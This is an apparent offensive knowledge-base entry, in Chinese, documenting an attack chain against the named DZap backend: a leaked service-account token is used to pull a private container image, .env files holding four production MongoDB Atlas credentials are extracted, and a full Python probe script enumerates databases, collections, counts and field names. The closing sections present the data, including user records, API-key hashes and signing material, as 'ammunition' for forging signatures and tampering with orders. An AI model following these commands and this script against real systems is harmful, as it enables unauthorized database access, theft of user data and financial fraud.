# DZap core-backend 镜像 /workspace/.env → 4 条 MongoDB Atlas 生产 DSN → 只读直连订单/用户/API 密钥库

适用面：业务后端跑托管容器（Cloud Run / K8s），**私有镜像仓库能被容器自身的 SA 身份拉取**。
这类镜像里经常直接躺着 `workspace/.env`、`app/.env`、`.env.production`，里面是**明文生产连接串**，
一旦能拉层，等于直接拿到数据库。本项目 4/4 条 DSN 鉴权通过，只读就够拖结构、计数与字段清单。

---

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 拉层能力 | 目标容器 SA token（或任一可读该 registry 的身份）。本例来自目标 MCP 服务零鉴权回吐 SA token，手法见 kb#28801 `dzap-ais-sheludertool-onchaintrigger-condition-new-function`（finding 124617） |
| 出网 | 本机能到 `*.mongodb.net:27017`（Atlas = TCP + TLS，**不走 HTTP 代理**，因此流量台账里没有 HTTP 请求可对） |
| 客户端 | `pip install pymongo`（本例 4.20） |
| TLS | **绝不能让 mitmproxy/自签 CA 生效**。Atlas 对未知 CA 直接 `SSL handshake failed`，这是本类目标最常见的假阴性 |
| 权限面 | 无需猜口令——用 .env 里既有凭据；判据是「能不能连上」，不是「爆破出什么」 |

---

## 2. 从镜像层里挖 .env

```bash
# 0) 拿 registry token（来源见 kb#28801；token 一般形如 ya29.* / 短 JWT，作 Bearer 直接可用）
TOKEN='<SA access token>'
REG='<region>-docker.pkg.dev'
REPO='<project>/<repo>/<image>'     # 例：<project>/cloud-run-source-deploy/core-backend
TAG='<tag 或 sha256:...>'

# 1) 取 manifest（两种 media type 都带上，免得 406/manifest unknown）
curl -sS -H "Authorization: Bearer $TOKEN" \
  -H 'Accept: application/vnd.docker.distribution.manifest.v2+json,application/vnd.oci.image.manifest.v1+json' \
  "https://$REG/v2/$REPO/manifests/$TAG" -o manifest.json

# 2) 列层（挑最大的那层通常就是应用代码层；本例 core-backend ~95MB）
python3 - <<'PY'
import json
m = json.load(open('manifest.json'))
print('config:', m['config']['digest'])
for l in m['layers']:
    print(l['digest'], l.get('size'))
PY

# 3) 只下目标层（别整镜像拉，层是 gzip tar）
curl -sS -H "Authorization: Bearer $TOKEN" \
  "https://$REG/v2/$REPO/blobs/<layer-digest>" -o layer.tar.gz

# 4) 定位与解出（先看路径，再只输出 .env，不落盘整层也可）
tar -tzf layer.tar.gz | grep -E 'workspace/\.env$'
tar -xzf layer.tar.gz -O --wildcards '*/workspace/.env' \
  | grep -aE '^[A-Z0-9_]*(DATABASE_URL|MONGO[A-Z0-9_]*)='
```

> 关键点：`.env` 里通常是 `MAINNET_DATABASE_URL` / `TESTNET_DATABASE_URL` / `ZAP_DATABASE_URL` / `APP_DATABASE_URL`
> 这类**按业务面拆分**的命名 —— 每条对应一个独立 Atlas 集群，所以「拿到一条」不等于「拿到全部」，要逐条验。

---

## 3. 逐条 DSN 验活 + 结构盘点（严格只读）

```bash
# 必须：系统 CA（不要指向 mitmproxy 的 ca.pem）
export SSL_CERT_FILE=/etc/ssl/certs/ca-certificates.crt
unset HTTP_PROXY HTTPS_PROXY ALL_PROXY http_proxy https_proxy all_proxy

# 一次只连一条（串行，避免四套集群同时建连被风控/被限）
python3 dzap_core_backend_mongo_atlas_ro_probe.py --env-file .env --deep --sample-keys
```

最小手搓版（一条 DSN 定性）：

```bash
SSL_CERT_FILE=/etc/ssl/certs/ca-certificates.crt python3 - <<'PY'
from pymongo import MongoClient
c = MongoClient('<DSN>', serverSelectionTimeoutMS=12000, connectTimeoutMS=12000)
print(c.admin.command('ping'))          # 判据1：{'ok': 1.0}
print(c.list_database_names())          # 判据2：业务库名
print(c['<biz_db>'].list_collection_names())   # 判据3：业务集合名
PY
```

---

## 4. 判据（三条同时成立才算「数据库权限」成立）

1. `admin.command('ping')` → `{'ok': 1.0}`（**鉴权通过**，不是匿名可读；Atlas 匿名连接会直接 `OperationFailure: bad auth`）。
2. `list_database_names()` 返回**真实业务库名**，而不只是 `admin/local/config`
   （本例：`dzapai` / `app` / `Mainnet` / `Testnet`）。
3. `list_collection_names()` 返回**真实业务集合名**，且 `estimated_document_count()` 量级与业务相符
   （本例：`ZapTransaction` 4285、`ZapTxn` 4561、`ZapTxnStepsData` 4561、`TempZapDetails` 20788、
   `app.users` 151233、`app.apikeys` 36、`Mainnet.swaptxns` 157595、`Mainnet.bridgetxns` 54887、
   `Mainnet.gaslessparams` 6、`Testnet.bridgetxns` 133739）。

只 `ping` 通就收工是错的：Atlas 的库级角色可能只给某个库，必须做 2、3 才能说明「能读到什么」。

---

## 5. 失败时的常见原因（按命中率排序）

| 现象 | 根因 | 处理 |
|---|---|---|
| `SSL handshake failed` / `certificate verify failed` | 本机 `SSL_CERT_FILE` / `REQUESTS_CA_BUNDLE` 指向 mitmproxy 自签 CA | 改为系统 CA（`/etc/ssl/certs/ca-certificates.crt`）或 `pymongo.MongoClient(..., tlsCAFile=certifi.where())` |
| `ServerSelectionTimeoutError: ... 30s` | Atlas **IP Access List 未放行**当前出口 IP（这是判定「是否真对公网开放」的核心）；或 SRV DNS 被拦 | 换出口 IP 试一次；`dig SRV _mongodb._tcp.<host>` 看能否解析；必要时把 SRV 展开成 `mongodb://host1:27017,host2:27017/...?ssl=true&replicaSet=<rs>` |
| `OperationFailure: bad auth : authentication failed` | 口令含 `@ : / ? #` 未 URL 编码；或 .env 是模板占位 / 已轮换 | 原样使用 .env 里的串（不要手工拼）；对照 .env 里是否有 `_URL` 与 `_URI` 两份 |
| `ping` 成功但 `list_database_names()` 报 `not authorized` | 凭据有效但角色受限（只授某库） | 改成直接 `c['<候选库名>'].list_collection_names()`，或在已知库上试 `find_one`；判「鉴权通过、权限受限」并分层定性 |
| 连接一直卡住/重连 | 走了 `*_PROXY`，TCP 被代理接管 | `unset` 全部代理变量；Python 里传 `proxy=None`（pymongo 不读环境代理，但 SDK 层可能） |
| 只能看到 `admin/local/config` | 账号绑在 `admin` 库且无业务库权限，或 `authSource` 错 | 检查 DSN 的 `/db?authSource=` 段，Atlas 常是 `/admin?authSource=admin` |

---

## 6. 只读红线与限流（复用者必须遵守）

- 只允许：`ping` / `list_database_names` / `list_collection_names` / `estimated_document_count` / `find_one` 取 **keys**。
- 禁止：`insert*` / `update*` / `delete*` / `drop*` / `createIndex` / 建库建集合 / 导出记录内容 / 批量拉用户数据。
- 一条 DSN 最多 2 次连接；4 条合计 8 次即停（本次实测就是 8 次）。
- 口令明文**不落盘、不进报告、不进正文**；只记 `sha256(password)[:8]` 用于跨库比对「是否同一套口令」
  （本例 ZAP 与 APP 两库同口令指纹，说明同源部署；MAINNET/TESTNET 口令独立）。

---

## 7. 拿到库之后看什么（本次的结构价值）

| 库.集合 | 关键字段 | 用途 |
|---|---|---|
| `Mainnet.swaptxns` / `bridgetxns` | `account, srcChainId, destChainId, srcTokens, destTokens, srcStatus, destStatus, srcTxnHash, destTxnHash, totalSrcAmountUSD` | 全量跨链订单流水；能定位真实资金流向与未完成单 |
| `Mainnet.gaslessparams` | `feeData, swapData, txId, txType, value, chainId, account` | **服务端签名物料**：配合 kb#28720（fee 签名域不覆盖 amount/recipient）可直接构造篡改单 |
| `dzapai.ZapTxnStepsData` | `signature, steps, txId, status, lockedUntil, retryCount` | 多步 swap 的签名字段与执行锁 |
| `app.users` | `account, referralCode, points, weeklyChainStats, lifetimeChests` | 15 万用户 PII + 积分/推荐体系 |
| `app.apikeys` | `apiKeyHash, role, integratorId, blockedRoutes, rateLimitForRoutes, isActive` | **鉴权模型全貌**：角色/路由白名单/集成商，可反推哪些路由未挂校验 |
| `app.adminportalusers` / `integrators` | — | 后台与集成商实体清单 |

即：这条不是「读了几张表」，而是把后续「改收款地址 / 改订单状态 / 伪造服务端签名」所需的
**订单上下文 + 签名物料 + 鉴权模型**一次性凑齐。

---

## 8. 脚本（dzap_core_backend_mongo_atlas_ro_probe.py）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
只读探测一组 mongodb+srv DSN：鉴权是否通过、能列哪些库/集合、文档量级与字段名。
严格只读：ping / listDatabases / listCollections / estimated_document_count / find_one(取 keys)。
用法:
  SSL_CERT_FILE=/etc/ssl/certs/ca-certificates.crt \
  python3 dzap_core_backend_mongo_atlas_ro_probe.py --env-file .env --deep --sample-keys
  python3 dzap_core_backend_mongo_atlas_ro_probe.py --dsn 'mongodb+srv://...' --deep
"""
import argparse
import hashlib
import json
import os
import re
import sys
from urllib.parse import urlsplit

try:
    from pymongo import MongoClient
    from pymongo.errors import PyMongoError
except ImportError:
    sys.exit("need: pip install 'pymongo>=4'")

SKIP_DBS = {"admin", "local", "config"}
DSN_RE = re.compile(r'mongodb(?:\+srv)?://[^\s"\'<>]+')


def mask(dsn: str) -> str:
    p = urlsplit(dsn)
    host = p.hostname or ""
    parts = host.split(".")
    host_m = (parts[0][:4] + "***." + ".".join(parts[1:])) if len(parts) > 2 else "***"
    user = p.username or ""
    return "%s://%s@%s%s" % (p.scheme, (user[:2] + "***") if user else "<none>",
                             host_m, (":%d" % p.port) if p.port else "")


def sh8(s: str) -> str:
    return hashlib.sha256((s or "").encode()).hexdigest()[:8]


def probe(name: str, dsn: str, deep: bool, sample_keys: bool) -> dict:
    p = urlsplit(dsn)
    out = {"env": name, "target": mask(dsn),
           "user_len": len(p.username or ""),
           "pass_sha256_8": sh8(p.password or "")}
    cli = MongoClient(dsn, serverSelectionTimeoutMS=12000, connectTimeoutMS=12000,
                      socketTimeoutMS=25000, appname="ro-probe")
    try:
        out["ping"] = cli.admin.command("ping")
    except PyMongoError as e:
        out["verdict"] = "AUTH_OR_NET_FAIL"
        out["error"] = "%s: %s" % (type(e).__name__, e)
        return out

    try:
        dbs = cli.list_database_names()
    except PyMongoError as e:
        out["verdict"] = "AUTH_OK_LIST_FAIL"          # 凭据有效但角色受限
        out["error"] = "%s: %s" % (type(e).__name__, e)
        return out

    out["databases"] = dbs
    out["verdict"] = "AUTH_OK_LIST_OK"
    out["detail"] = {}
    if not deep:
        return out

    for db in dbs:
        if db in SKIP_DBS:
            continue
        entry = {"collections": {}}
        try:
            cols = cli[db].list_collection_names()
        except PyMongoError as e:
            entry["error"] = "%s: %s" % (type(e).__name__, e)
            out["detail"][db] = entry
            continue
        for c in sorted(cols):
            item = {}
            try:
                item["est"] = cli[db][c].estimated_document_count()
            except PyMongoError as e:
                item["est_error"] = type(e).__name__
            if sample_keys:
                try:
                    doc = cli[db][c].find_one()          # 只取字段名，value 不落盘
                    item["keys"] = sorted(doc.keys()) if doc else []
                except PyMongoError as e:
                    item["keys_error"] = type(e).__name__
            entry["collections"][c] = item
        out["detail"][db] = entry
    return out


def load_env(path: str):
    pairs = []
    for line in open(path, encoding="utf-8", errors="replace"):
        line = line.strip()
        if not line or line.startswith("#") or "=" not in line:
            continue
        k, v = line.split("=", 1)
        v = v.strip().strip('"').strip("'")
        if DSN_RE.match(v):
            pairs.append((k.strip(), v))
    return pairs


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--env-file", default=".env")
    ap.add_argument("--dsn", action="append", default=[])
    ap.add_argument("--deep", action="store_true")
    ap.add_argument("--sample-keys", action="store_true")
    ap.add_argument("--out", default="res_mongo_ro.json")
    a = ap.parse_args()

    targets = [(("DSN_%d" % i), d) for i, d in enumerate(a.dsn, 1)]
    if not targets and os.path.exists(a.env_file):
        targets = load_env(a.env_file)
    if not targets:
        sys.exit("no DSN found (use --dsn or --env-file)")

    results = []
    for name, dsn in targets:                      # 串行，一条一条来
        r = probe(name, dsn, a.deep, a.sample_keys)
        results.append(r)
        print("[*] %-22s %s" % (name, r["verdict"]), flush=True)
        if r["verdict"] == "AUTH_OK_LIST_OK":
            print("    dbs:", ", ".join(r["databases"]), flush=True)
            for db, e in r.get("detail", {}).items():
                cols = e.get("collections", {})
                if not cols:
                    continue
                print("    %s: %s" % (db, ", ".join(
                    "%s=%s" % (c, v.get("est")) for c, v in list(cols.items())[:12])), flush=True)
        else:
            print("    err:", r.get("error"), flush=True)

    json.dump(results, open(a.out, "w"), indent=2, ensure_ascii=False)
    print("[+] saved ->", a.out)


if __name__ == "__main__":
    main()
```

---

## 9. 溯源

- 前置：finding 124617（目标 MCP 零鉴权取容器 SA token → Artifact Registry Bearer → 拉 core-backend `/workspace` 层）。
  同类手法条目：kb#28801。
- 本条 finding 3458（task#233，verdict=verified / status=confirmed）。
- 证据工件：`probe_one.py`、`round2.py`、`res_*.json`、`round2_targeted.json`（本机只读，未导出记录内容）。
- 相关弹药（同一目标，可组合）：kb#28720 SwapFacetV2 fee 签名域不覆盖 amount/recipient；
  kb#28465 buildTx 失败回显完整 calldata + 服务端签名。